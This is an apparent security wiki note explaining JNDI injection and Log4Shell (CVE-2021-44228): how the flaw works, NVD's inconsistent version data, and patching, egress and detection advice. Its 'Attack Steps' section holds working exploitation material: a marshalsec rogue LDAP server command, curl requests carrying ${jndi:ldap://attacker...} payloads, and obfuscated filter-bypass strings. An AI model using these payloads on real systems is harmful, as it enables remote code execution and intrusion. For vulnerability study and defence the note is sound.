# JNDI Injection and Log4Shell

JNDI (Java Naming and Directory Interface) lets Java code look up and **instantiate remote objects by name** — when attacker-controlled input reaches a JNDI lookup, that lookup can be pointed at a malicious server that returns a Java class to load and execute, giving unauthenticated RCE. Log4Shell (**CVE-2021-44228**) turned this into one of the most widely exploited bugs in history because the sink was hiding inside routine **log messages**.

## Overview

`javax.naming.InitialContext.lookup()` supports pluggable providers — `ldap://`, `rmi://`, `dns://` — and for LDAP/RMI, the response can include a **Java class reference** (`javaFactory`/`javaCodebase` attributes) that the JVM will fetch from an attacker-controlled URL and instantiate. This is the same class of primitive as the gadget-chain sinks in [[Insecure-Deserialization-Chains]] — the SOURCE here is any code path that hands attacker-controlled text to a JNDI lookup, and the SINK is the remote class load.

Log4j 2 evaluated `${jndi:...}` **lookup syntax inside logged messages** by default — so anything an application logged (a `User-Agent` header, a username, a form field) that flowed through `Logger.error("... {}", userInput)` was parsed for `${...}` substitutions, including `${jndi:ldap://attacker/x}`. No deserialization of a blob was needed; just getting the string logged was enough.

> [!note] What NVD's record actually says — and where it disagrees with itself
> Per the [NVD entry for CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228), NVD's own record is scored **CVSS v3.1 10.0 (Critical)**, vector `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`, and carries **CWE-917** (Improper Neutralization of Special Elements used in an Expression Language Statement) as the NVD-assigned weakness, alongside CWE-20/CWE-400/CWE-502 assigned by Apache as the CNA. On the affected-version range, NVD's own record is **internally inconsistent, and this note is not picking a side**: the free-text description states "Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1)," and separately says "From log4j 2.15.0, this behavior has been disabled by default. From version 2.16.0 ... this functionality has been completely removed" — read on its own, that wording places 2.15.0 inside the affected range. But NVD's structured, scanner-facing CPE match data for this record uses `versionEndExcluding: 2.15.0`, which means NVD's own machine-readable configuration does **not** flag 2.15.0 as vulnerable. This description-vs-CPE split is exactly why published "affected versions" claims disagree across vendors and writeups — some say "through 2.14.1," some say "through 2.15.0" — and it is why, separately, a bypass CVE (2021-45046) exists at all: it covers the gap in 2.15.0's non-default-configuration behaviour regardless of which reading of the range you take. That follow-on bypass is not part of this CVE's own record and is noted here only for orientation, not as a claim attributed to CVE-2021-44228.

## Attack Steps

The concrete tooling below — `marshalsec` as the rogue-LDAP server, the specific bypass syntaxes, and the `trustURLCodebase` pivot — comes from public proof-of-concept research and vendor hardening notes published around the disclosure, **not from the NVD advisory itself**, which describes the flaw but not an exploitation toolchain. Treat the commands as documented community/vendor tradecraft, cited accordingly below.

```bash
# Stand up a rogue LDAP server that serves a malicious Java class reference
# (marshalsec, by Moritz Bechler, is the tool documented in the original
# public proof-of-concept writeups for this bug)
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer \
  "http://attacker/#Exploit" 1389

# Host the compiled malicious class the reference points to
python3 -m http.server 8000   # serving Exploit.class from ./ (compiled to run() something)

# Trigger it: any logged/attacker-influenced string reaching Log4j
curl -A '${jndi:ldap://attacker:1389/Exploit}' http://target/
curl -H 'X-Api-Version: ${jndi:ldap://attacker:1389/Exploit}' http://target/

# Blind confirmation without a payload host — just prove the lookup fires (DNS OOB)
curl -A '${jndi:dns://attacker.oastify.com/a}' http://target/
```

Bypass filters that block the literal string `jndi` with Log4j's own lookup-nesting syntax (documented in post-disclosure community writeups, exploiting the same nested-lookup evaluation the logging library itself performs):

```text
${${lower:j}ndi:ldap://attacker/x}
${${::-j}${::-n}${::-d}${::-i}:ldap://attacker/x}
${jndi:${lower:l}${lower:d}ap://attacker/x}
```

Since JDK **8u191** (and the corresponding 7u201/6u211 back-ports), Oracle's JDK ships `com.sun.jndi.ldap.object.trustURLCodebase` defaulting to `false`, which blocks the classic remote-class-load path shown above for LDAP on a current JDK. This is a **JDK-level default**, documented by Oracle's own release notes rather than a term of the Log4j CVE record — attackers on a hardened JDK instead pivot to **deserialization gadgets returned via the LDAP `javaSerializedData` attribute** (the same ysoserial chains from [[Insecure-Deserialization-Chains]]), or target older/unpatched JDKs or RMI, which had different mitigation timelines.

## Detection & Remediation

- **Patch Log4j to ≥2.17.1** (or migrate off it) — per NVD's own record for the message-lookup issue, the fix path runs from the "disabled by default" change in 2.15.0 through complete removal in 2.16.0; 2.17.1 additionally closes the related deserialization CVE (2021-44832) for RCE via a JDBC Appender — that is a separate CVE from the one this note discusses and is named here only so a patch target isn't mistaken as covering everything with one version number.
- **Restrict outbound connections** from application servers to LDAP/RMI/DNS destinations they have no business reaching — blocks exploitation even on an unpatched host, since the callback never completes.
- **Keep the JDK current** — `trustURLCodebase=false` (default since 8u191/7u201/6u211 per Oracle) blocks the remote-classload variant, though not the deserialization-gadget variant described above.
- **Detection**: WAF/IDS signatures for `${jndi:` and its obfuscated nested-lookup variants in headers/bodies/logs; egress alerts on outbound LDAP/RMI from application servers that should never originate such connections; canary DNS lookups to attacker-controlled domains showing up in passive DNS as a blind-confirmation signal.
- **General principle**: never let attacker-controlled strings reach a JNDI lookup, template engine, or logging framework's expression-evaluation syntax without strict allow-listing — this class of bug recurs whenever a "convenience" substitution feature is applied to untrusted input by default.

## References

- [NVD — CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
- [Apache Log4j Security Vulnerabilities](https://logging.apache.org/log4j/2.x/security.html)
- [marshalsec — Bechler, pre-Log4Shell JNDI-exploitation research tool](https://github.com/mbechler/marshalsec)
- [CWE-917 — Improper Neutralization of Special Elements used in an Expression Language Statement](https://cwe.mitre.org/data/definitions/917.html)

## Related

- [[Insecure-Deserialization-Chains]]
- [[Server-Side-Template-Injection(SSTI)]]
- [[OS-Command-Injection]]
- [[Source-Code-Review-Methodology]]
